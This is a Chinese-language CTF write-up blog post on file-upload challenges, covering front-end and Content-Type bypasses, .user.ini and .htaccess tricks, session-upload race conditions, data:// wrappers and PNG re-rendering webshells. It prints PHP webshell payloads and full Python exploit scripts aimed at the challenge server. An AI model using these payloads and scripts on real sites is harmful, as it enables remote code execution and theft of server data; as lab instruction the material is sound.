---
title: 浅谈文件上传
date: 2026-12-03
category: CTF
tags:
  - CTF
  - Writeup
  - web
summary: 文件上传什么的...应该很有趣吧
draft: false
---


# 浅谈文件上传

>紧接着之前的 PHP 特性，我们来学学文件上传，从这里开始，源码就会变得长了一些了

## 上题


### pt.1.1 前台校验不可靠

有多不可靠，我们看到了源码中的两段
```html
<div class="layui-container">  
  <div class="layui-row" style="height: 40px;"></div>
  <div class="layui-elem-quote">
      <p id="result">前台校验不可靠</p>
  </div>
  <div class="layui-row">
	    <div class="layui-col-md12">
	    	<button type="button" class="layui-btn" id="upload" lay-data="{url: 'upload.php', accept: 'images',exts:'png'}">
			  <i class="layui-icon">&#xe67c;</i>上传图片
			</button>
	    </div>
  </div>
</div>
  <div class="layui-row" style="height: 440px;"></div>
```

我们先拆开这一段中，看到 button这里

```html
	    	<button type="button" class="layui-btn" id="upload" lay-data="{url: 'upload.php', accept: 'images',exts:'png'}">
			  <i class="layui-icon">&#xe67c;</i>上传图片
			</button>
```

首先这一段中我们发现这是一个button元素（\<button\>...\</button\>），然后 type 属性是 `button` （习惯写法），那个class是样式，是按钮皮肤，不用管

我们重点看 `id="upload"` 这是 HTML 与 JS 的接头暗号，把这个button赋上了 `upload` 的名字

然后后面的 `lay-data=...` 是一个自定义属性，因为 HTML 是允许往任何标签上挂属性的，推荐写法是 `data-*` 前缀，当然这里的 `lay-data` 是layui的命名。问题就在于它只是一个属性，只有被 JS 或者 CSS 读到的时候才会产生效果，但是问题就在于我们后面看到的 JS 源码，我们提前透露一下：这个 JS 源码的所有配置都来自于 `upload.render(...)` 里面传入的对象，而这个 `lay-data` 是layui的，upload不会读，所以这个是烟雾弹，完全不用理他...吗？

（实则不然，后面有大用，但是现在我们还先认为没有用）

后面的 `<i></i>` 是空内联（同一行）标签，用来放小图标的（这里的 `&#xe67c` 就是一个图标字体，是一个箭头）

接下来审 JS 源码
```js
layui.use('upload', function(){
  var upload = layui.upload;
   
  //执行实例
  var uploadInst = upload.render({
    elem: '#upload' //绑定元素
    ,url: '/upload/' //上传接口
    ,done: function(res){
    	if(res.code==0){
    		$("#result").html("文件上传成功，路径："+res.msg);
    	}else{
    		$("#result").html("文件上传失败，失败原因："+res.msg);
    	}
      
    }
    ,error: function(){
      $("#result").html("文件上传失败");
    }
  });
});
```
它告诉我们上传的接口位于 `/upload/` 而不是之前的 `lay-data` 
**但是我们上传一个真正的文件，抓包发现，虽然传的目标接口是`upload`，但是显示接口错误**，那真正的接口在哪里呢？这里先存个疑，我们接着往下看看

我们确定了元素就是来自于我们刚刚在 HTML 语言上传的“图片”，但是这个图片虽然说是仅限 PNG，但是我们在这个 JS  上看到，实际上这个接口完全不过滤任何形式的文件啊，也就是说：如果我们上传一个 PHP 的文件，然后写 RCE 呢？这样的话是不是可以过呢？

实则不然，我们传了一个 PHP 之后回显说包含不支持的格式，那肯定有我们没有发现的地方存在着筛子，我们看看 layui 的上传组件源码
```js
switch(options.accept){
  ...
  default: // 图片文件
    layui.each(value, function(i, item){
      if(!RegExp('\\w\\.('+ (exts || 'jpg|png|gif|bmp|jpeg$') +')', 'i').test(escape(item))){
        check = true;
      }
    });
    if(check){
      that.msg('选择的图片中包含不支持的格式');   // 看到的提示
      return elemFile.value = '';                // return，请求根本没发出
    }
```

也就是说是存在着筛子的，而之前提到的 `lay-data` 也有了它的用武之地
但是我们注意到了这个正则没有绑定说这个png一定在最后一个，这和我们之前的老叟戏顽童的part2是一样的

```js
// 点击上传容器
options.elem.off('upload.start').on('upload.start', function(){
  var othis = $(this), data = othis.attr('lay-data');
  if(data){
    try{
      data = new Function('return '+ data)();   // 把属性内容当 JS 求值
      that.config = $.extend({}, options, data); // 合并进配置！
    } catch(e){ ... }
  }
  ...
});
```

也就是说这些属性都有它的作用，且是由运行时候的源码及其版本决定的

那么我们怎么确定上传接口到底是 /upload/ 还是 /upload.php 呢？不管了我们直接upload，发现我们最后上传成功的路由是 `/upload.php` 而我们访问文件的接口是 `/upload` 原来如此！ 

而且校验在前台，而不在后端，那么我们就可以在发包的前一刻给他拦截下来，修改数据之后再发包

那我们有三种打法，一种是我们先传一个正常的图片，然后在BP里面把名字改了，内容改了，就行
而另一种则是构造 `test.png.php` 这样的格式，因为最后的格式是由最后一个后缀决定的，所以我们这样也是可以实现的（双后缀绕过），当然这需要看看后端认不认这个格式，因为这需要结合服务器的配置。当然这道题认了，我们就做出来了，后面也就随便打打就能出flag
而第三种则是我们可以直接改前端代码，我们比如把这里 lay-data 里面的 png 给改成 php 这样也可以绕过的，当然改的代码这里先不给出，后面会提到的

### pt.1.2 如果是后端校验呢

我们没办法做很多事情，只能在发包这里下手
首先是需要注意一下，上一关我们没有提到最后的发包的路由到底是哪里，其实是 `upload.php` 而不是 `/upload/` ，前者是我们发的目标（不往这里发会报路由错误），而后者则是我们存放文件的地方，那我们这一次发的时候我们靠回包来看

```http
POST /upload.php HTTP/1.1
...

------WebKitFormBoundaryfMh9am9RUgmp76kH
Content-Disposition: form-data; name="file"; filename="1.png"
Content-Type: image/png

------WebKitFormBoundaryfMh9am9RUgmp76kH--

```
回包
```http
{"code":0,"msg":"upload\/1.png"}
```
是成功的

但是我们发
```http
POST /upload.php HTTP/1.1
...

------WebKitFormBoundaryuDX4Ry0iSVxZIcWa
Content-Disposition: form-data; name="file"; filename="test.png.php"
Content-Type: application/octet-stream

<?=@eval($_GET['c'])?>
------WebKitFormBoundaryuDX4Ry0iSVxZIcWa--
```
回包是
```http
{"code":2,"msg":"\u6587\u4ef6\u7c7b\u578b\u4e0d\u5408\u89c4"}
```
很显然嘛是失败了

于是这道题后端校验，相当于黑盒了，我们没办法确定它到底在哪里给我们拦住的，我们只能测：你说会不会是 `Content-Type` ，于是我们发了
```http
------WebKitFormBoundaryhuTTijBAB1WNkERe
Content-Disposition: form-data; name="file"; filename="test.png.php"
Content-Type: image/png

<?=@eval($_GET['c'])?>
------WebKitFormBoundaryhuTTijBAB1WNkERe--
```
和刚刚没过的相比，仅仅是 `Content-Type` 的区别，但是过了校验

那我们接下来就随便打了

### pt.1.3 .user.ini 

你说的对，但是如果我们后端校验的时候，明令禁止 php 放最后一位呢？

但是我们要知道的是将 php 文件和非 php 文件隔离开的任务是交给我们的 Web 服务器（nginx/apache）干的，他们根据系统的配置于后缀（一般php都可以过，当然你也可以配置下把 `.jpg` 的文件给放到 php 解析器），将文件内容中交给 php 解析器，解析器再把 `<?php` 标签的内容作为 PHP 代码给执行了

然后我们要做的，就是用一个东西，将非 php 后缀的内容给读出来放给 php解析器去解析里面的内容

>.user.ini 是php的目录级的配置文件，相当于一个地区的法律，作用范围是当前目录及其子目录，和 apache 里的 `.htaccess` 是类似的
>只适用于 CGI/FastCGI SAPI的前提 ——PHP 引擎和"外部环境"之间的接口层 ，决定 PHP 以什么方式被启动、请求数据怎么传进来、输出怎么送出去的一种协议
>当然，相对于区域配置文件，我们的 `php.ini` 就是全局配置，是碰不到的

我们往规则里面写
```
auto_prepend_file=1.png
```
意思就是，该目录下任何 PHP 脚本被执行之前，都会先 include 一遍 `1.png` ，而我们知道了 include 是语言结构、不是函数，它直接把文件内容交给 PHP-FPM 解析，不再经过 Web 服务器的后缀判断，这样就会把文件内容中存在 `<?php..` 的 php 语言给执行了

当然我们改名字的时候只能在发包这里把名字后缀改成 `.ini` ，因为我们其实还是有前端检测的（虽然也可以改掉吧）

当然这道题我们去哪里找回显呢？因为我们的触发目录位于 `/upload/` 下，所以我们自然访问 `/upload/`之后，默认进入 `upload/index.php` 就可以看到回显了

这个方法适用于非常多的绕过，然后如果限制了 php 这个字符的输入，你其实还可以写
```php
<?=system("cat ../f*");?>
```
这样完全没有 php

然后如果给你把 `;` 给ban了的话其实也是可以直接去掉的，没问题的

如果给你ban 了 `()` 你还可以用 
```php
<?=`cat ../f*`?>
```

如果这些都不行，ban了 
```
\` () {}
```
我们还能运用 include ，因为 include 函数框内容是可以以一下的形式存在的：

```php
include $c;
include "1.png";
include($_GET['x']);
include"/var/log/nginx/access.log";
```
甚至可以不用中间间隔的括号，这是好事啊，那么接下来打就简单了

### pt.1.4 文件头校验

如果说过滤的时候加了文件头校验呢？
现在连 `.user.ini` 都放不进去了
其实没有关系
我们可以这么写

```ini
GIF89a
auto_prepend_file=1.png
```
第一行是GIF 的文件签名（当然加别的也是可以的），我们只要在 auto... 前面加这个就行了

当然，如果你是手动写的 png 文件的话，开头也是要写文件签名的


### pt.1.5 加上竞态 OR 伪协议

如果这道题黑名单有 
```
.php . ; ( [ `  
```
我们就会一个函数都写不出来，我们只能include 一个路径，而且这个路径不能含有 `.` ，且能被我们控制
那我们可以使用竞态的方式来打

我们 include `/tmp/sess_abc` 这是我们的文件上传的时候的session，但是要想 include 必须要满足文件足够大，访问次数多，我们就能拿到里面那一段我们自己写的 php，就可以 RCE 了，当然我们之前已经具体讲过了 竞态，感兴趣的可以回去看看
[PHP文件包含 · Cola_CaO](https://co1acao.com/post/web-command-execution-pt3#h-5)

不过这里会给出竞态的脚本
```python
import requests, threading, re, time

base = "https://"
code = "<?php system('cat /flag;ls /');?>"
cookie = {"PHPSESSID": "abc"}   # 必须和文件 1 里的 sess_abc 对应

def write():
    s = requests.session()
    while True:
        try:
            s.post(base + "/upload/index.php",
                   files={"file": ("x.png", b"A" * 262144, "image/png")},
                   data={"PHP_SESSION_UPLOAD_PROGRESS": code},
                   cookies=cookie, timeout=10)
        except Exception:
            pass

def read():
    s = requests.session()
    while True:
        try:
            r = s.get(base + "/upload/index.php", timeout=10)
            m = re.search(r"ctfshow\{[^}]+\}", r.text)
            if m:
                print("FLAG:", m.group(0)); return
        except Exception:
            pass

threading.Thread(target=write, daemon=True).start()
threading.Thread(target=read, daemon=True).start()
time.sleep(180)
```
怕你们懒得去看，这边也大概讲解一下，就是传文件的时候会产生一个 `/tmp/sess_abc` ，这个 sess_abc 实际上的生命周期很长，但是由于里面的内容会刷新快照，而这个文件在上传时候里面的data里的 `PHP_SESSION_UPLOAD_PROGRESS` 如果有的话可以是我们自己写的命令，相当于我们可以在上传的时候曲折地 RCE ，一旦上传结束，快照刷新，命令也就消失了（当然这不代表sess_abc 里面什么内容都没有了，只是我们的命令和上传文件的信息消失）

唯一的问题是这个临时文件的存在仅在文件传输的过程中，在这道题里面因为我们是随便传到了一个存在的目录下，里面的内容随便，当然要求是这个文件要大一些，这样才能给后面的 read 函数留足机会

真正的 `include'/tmp/sess_abc'` 是我们早就发的文件 `1` ，我们的 read 函数只是不停的刷新这个网页，然后每次刷新尝试找 flag

这样就行了


当然这道题我们其实还可以利用 data 伪协议，因为 data没有 `.` 只有 `,` 
```php
GIF89a
<?=include"data://text/plain\x3Bbase64\x2CPD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg=="?>
```
这里面的 `\x3B` 是 `;` 而 `\x2C` 是 `,` 后面的内容是 `<?php system($_GET[1]);?>`

这样也可以过

当然这道题还有一个小问题就是不让传 `.` 所以我们文件名直接不加后缀也是可以的 


### pt.1.6 PRO竞态

如果这次后端每次都会把我们写的文件给清空，导致了我们没办法读到内容，这个时候我们就不能用 `1` 的文件来写了，我们得直接专注于 `.user.ini` 在里面直接 require 到 `/tmp/sess_abc` 。这是我们要读的地方

竞态竞态，肯定也要有个写的部分让它写一个大文件让 sess 保持存在，然后这边其实在和 AI 对话的时候产生了分歧：
我们当时在发第一个脚本的时候，因为文件非常大而且高并发，低延迟（几十毫秒发一波），而一个文件的上传时长需要几百毫秒，服务端一口气也只能接五六个线程来处理，这就导致了请求的堆积，最后死掉了。然后解决办法也很简单就是我们把每一个线程都让它内部串行——即当该线程的发包结束了之后再发下一个包，尽可能减少堆积

然而AI 认为不仅仅是请求堆积的问题，而且推断发的目录不能是 `/upload/` ，因为这样会导致在发的时候那一次会同时触发一次 `.user.ini` 的对 `/tmp/sess_abc` 的请求，所以在发包这里，AI会把发包的目录换成根目录。但是实际上我却觉得，既然你读 `/upload/` 的时候是并发+循环的，而 `sess_abc` 是随着上传内容的增加，以快照的形式修改自己本身的内容（即整块内容全部重新刷新一遍，而不是在尾部添加数据，但是这里前面我们已经写的php语句是不会改的），那么哪怕你多发送第一次的请求，也不会导致整段垮掉，最多也只可能是上传的时候因为快照还没有把 php 语句给更新上去，导致我们没有读到 flag，当然经过验证，最终也证实了我的猜想是对的，所以这个也要学会去质疑 AI 啊

```python
import re, threading, time, requests, urllib3
urllib3.disable_warnings()
BASE  = "https://..."
CODE  = "<?php echo 'RCEMARK';system('cat /flag;cat ../flag.php;ls /');?>"
COOKIE = {"PHPSESSID": "abc"}
BLOB  = b"A" * 131072
HIT   = None

def new_session():
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    return s

def writer():
    s = new_session()
    while HIT is None:
        try:
            s.post(BASE + "/", files={"file": ("x.png", BLOB)},
                   data={"PHP_SESSION_UPLOAD_PROGRESS": CODE},
                   cookies=COOKIE, timeout=10)
        except Exception:
            pass

def reader():
    global HIT
    s = new_session()
    while HIT is None:
        try:
            r = s.get(BASE + "/upload/", cookies=COOKIE, timeout=10)
            if "RCEMARK" in r.text or "ctfshow{" in r.text:
                HIT = r.text
        except Exception:
            pass

for f in (writer, writer, reader, reader, reader):
    threading.Thread(target=f, daemon=True).start()

t0 = time.time()
while time.time() - t0 < 120 and HIT is None:
    time.sleep(0.2)

print(re.search(r"ctfshow\{[^}]+\}", HIT).group(0) if HIT else "no hit")

```


### pt.2.1 二次渲染的图片马

这道题不让我们传 `.user.ini` 了，显示只能传 `png` 格式的文件，而且有内容校验，而且不止看文件头，且里面包含了的 `tEXt` 的注释块会被删除，服务器内部大概是执行了类似
```php
$img = imagecreatefrompng($tmp);   // 解码成像素
imagepng($img, $target);           // 重新编码存盘
```
这样的命令

这就是二次渲染，传上去的是解码之后的图像而不是源文件

所以我们要让滤波之后的行字节含有php代码，才能过这层重编码

那我们要怎么看文件呢？源码给了我们提示
```js
layui.use('upload', function(){
  var upload = layui.upload;
   
  //执行实例
  var uploadInst = upload.render({
    elem: '#upload' //绑定元素
    ,url: '/upload/' //上传接口
    ,done: function(res){
    	if(res.code==0){
    		$("#result").html("文件上传成功 <a href='download.php?image="+res.msg+"' target='_blank'>查看图片</a>");
    	}else{
    		$("#result").html("文件上传失败，失败原因："+res.msg);
    	}
      
    }
    ,error: function(){
      $("#result").html("文件上传失败");
    }
  });
});
```
我们发现这里给了我们一个 `download.php?image=..` 的访问路径，那么我们推论：这个文件在背后上传的时候是被解码了，之后被 php 解析了，然后我们可以推测对图片的读取是 `include` 而不是 `readfile` ，因为 include 会把里面的 php 语言给解析了，而 readfile 不会，这样的话就没有 RCE 了（当然可以用路径穿越看看，也是可以读出来的），因此我们可以先猜测如此

检验方法很简单，我们只要在像素块里放一个能被解析出来的马，然后download 下来看看这个 php 内容还在不在，如果在就是 readfile，否则是 include


那么剩下的问题就是怎么让解码之后，让 php 的语句露出来

然后这里的编码会涉及到png从像素行变成 IDAT 数据的流程

```
像素行 P ──libpng 选一个滤波 F──> 滤波后的行 D ──zlib 压缩──> IDAT 数据
                                                    │
                          zlib 选 stored 块时：D 的每个字节原样写进文件
```
问题在于我们无法直接控制D，我们只能控制P，而这个F并非我们说了算的，实际上是有算法

```text
sum = Σ (v if v < 128 else 256 - v)
```

我们要做的就是让滤波之后的 D 变成我们要的 php 语言，让 libpng 选择我们要的滤波 F ，v是滤波之后的候选行的每个字节，5个滤波规则都算一遍然后取最小（平手按 None/Sub/Up/Avg/Paeth 顺序），不过这块内容只做了解即可

然后最后zlib的时候当数据不可压缩的时候才会选择 stored 块（所以其它行也要写随机噪声不然会被压缩）

| F     | 正向（libpng 编码）                                 | 反向（你造像素 P）                          |
| ----- | --------------------------------------------- | ----------------------------------- |
| None  | D[i] = P[i]                                   | P[i] = D[i]                         |
| Sub   | D[i] = P[i] − P[i−3]                          | P[i] = D[i] + P[i−3]                |
| Up    | D[i] = P[i] − Prev[i]                         | P[i] = D[i] + Prev[i]               |
| Avg   | D[i] = P[i] − ((P[i−3]+Prev[i])>>1)           | P[i] = D[i] + ((P[i−3]+Prev[i])>>1) |
| Paeth | D[i] = P[i] − Paeth(P[i−3],Prev[i],Prev[i−3]) | P[i] = D[i] + Paeth(...)            |
>注意左邻是前一个像素（RGB 即 i−3）

然后滤波这一块其实我们不用做特别多的了解，只要选好路之后，剩下用脚本就行了

```python
import os, re, sys, zlib, struct, requests, urllib3
urllib3.disable_warnings()

B = sys.argv[1].rstrip("/")
PAY = b"<?php echo 'RCEMARK';system('cat /flag;cat /var/www/html/flag.php;ls /');?>"
W, H, BPP = max(64, len(PAY)), 64, 3

def chunk(t, d):
    return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)

def make_png():
    row_len = W * BPP
    rows = [bytearray(os.urandom(row_len)) for _ in range(H)]   # 噪声 -> zlib 走 stored 块
    r = bytearray(row_len)
    off = os.urandom(1)[0] % (row_len - len(PAY) + 1)
    for i in range(row_len):
        l = r[i - BPP] if i >= BPP else 0
        if off <= i < off + len(PAY):
            r[i] = (PAY[i - off] + l) & 255        # Sub 滤波输出 = PAY
        else:
            r[i] = 128 + os.urandom(1)[0] % 25 - 12  # 128±12：其他滤波分数变高
    rows[32] = r
    raw = b"".join(b"\x00" + bytes(x) for x in rows)
    ihdr = struct.pack(">IIBBBBB", W, H, 8, 2, 0, 0, 0)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr)
            + chunk(b"IDAT", zlib.compress(raw, 6)) + chunk(b"IEND", b""))

s = requests.Session(); s.trust_env = False; s.verify = False
for _ in range(10):
    try:
        name = s.post(B + "/upload.php", files={"file": ("t.png", make_png(), "image/png")},
                      timeout=20).json().get("msg", "")
        if PAY not in s.get(B + "/upload/" + name, timeout=20).content:
            continue                               # 没活过重渲染，换一张重试
        out = s.get(B + "/download.php?image=" + name, timeout=20).content
        print(re.search(rb"ctfshow\{[^}]+\}", out).group(0).decode())
        break
    except Exception:
        pass
```


**如果是JPG呢**
>当然这里仅作初步的了解，再仔细讲的话还会涉及一些 哈夫曼编码表 之类的内容，感兴趣的话可以自行了解

因为 JPG 会对文件进行压缩，所以这道题我们不能和之前一样过了，但是 JPEG 虽然在绝大多数地方都会把我们输入的内容给弄糊，还是有那么一些地方是解码重新量化之后，得到的两个系数是相同，（这是字节串的本身性质，某个 payload 的bit stream 解码成系数C之后重新编码量化还是 C）所以我们传入一张图片，里面填了我们的payload，然后在本地输出这张图片，看看输出部分是否还存在这个payload，有的话就可以 RCE 了，没有就要多试试，当然本地环境是要和线上环境一样才行

>顺便说一下影响payload是否存在的因素不只是 payload 本身的字节流，还有它的位置，编码器的参数


### pt.2.2 .htaccess

题目提示是：**httpd** ，这个是 HTTP daemon 的缩写，HTTP 守护进程，在这里指的基本上就是 **Apache HTTP Server** 而 Apache 的可执行文件就叫 httpd 

另外，nginx的程序是 nginx 

接下来的这道题目只要我们把里面的 jpg 里面的内容被 php 执行，和之前我们的 png 里面写木马类似，当然不是从像素层面，是直接在请求体里面写即可，但是要求只能是 .jpg 格式，而且我们这里因为提示我们是 httpd 而不是之前默认的 php-fpm（如果是这个运行模式，那我们是可以运用 `.user.ini` 的，但是我们这里提示了 httpd 的，所以我们要来试试 apache 的 .htaccess）
当然这里没说这两个对立，只是它既然这么提示我们了，我们就往这条路走

这个 `.htaccess` 可以类似于 `.user.ini` 一样的地区规则，不过这个 `.htaccess` 本身是部署在了 web 服务器层而非 php 解释器层（.user.ini） 

我们要做的是让 jpg 被当作 php 处理，相当于 jpg 文件被 web 服务器直接交给了 php 的解释器，而不是之前 .user.ini 那样只把文件里的 PHP 交给 PHP 解释器。也就是我们要让 apache 把整个文件都交给 php 解释器（mod_php），把里面的php语言给执行，当然我们需要考虑 Apache 的 AllowOverride 配置以及 PHP 的接入方式...在这里是都给我们配置好了的

而请求体也很好写
```http
------WebKitFormBoundarymjpS9GUYUMCjBDAw
Content-Disposition: form-data; name="file"; filename=".htaccess"
Content-Type: image/jpeg

AddType application/x-httpd-php .jpg
------WebKitFormBoundarymjpS9GUYUMCjBDAw--
```
这里的 content-type 纯属是为了过后端校验的，不用管他
下面的这一行 `AddType application/x-httpd-php .jpg` 意思就是把所有 jpg 扩展名的全部都拿给 mod_php 去解析

然后我们传 jpg 文件在请求体里面写点木马就行了


### pt.2.3 免杀

什么是免杀？免杀就是免除查杀，就是让你注入的木马在杀毒软件这类查杀工具面前不被识别、不被拦截

这里我们可以尝试一下，发送 `1.php` 是可以的，但是我们里面写的内容是要被检查的，相当于 php 特性 或者 命令执行 里面的一些筛子（当然如何绕过这些我们就不在这里长篇大论了，感兴趣的可以往前看看），或者说就是 `disable_function` 吧，就比如你发现了 `system` 不行，你就可以用反引号看看可不可以

当然如果在这里你觉得 php 限制太多了我们还可以用 UA 绕过，利用 `.user.ini` 然后在里面写上
```php
auto_prepend_file=/var/log/nginx/access.log
```
之后就可以过（当然前提是这些字符合法）

然后如果根目录给你 403 了，记得自己建一个文件（这里创建一个 1.php 是可以的），在能访问到的文件下再使用查询串（当然是相对子目录）


## 总结

文件包含其实还好，但是有些题还是比较阴间的，基本上一道题就是一个知识点吧
但是做来做去都是那样的题目，理解原理即可

<blockquote style="text-align:right">Cola_CaO<br>2026.12.03</blockquote>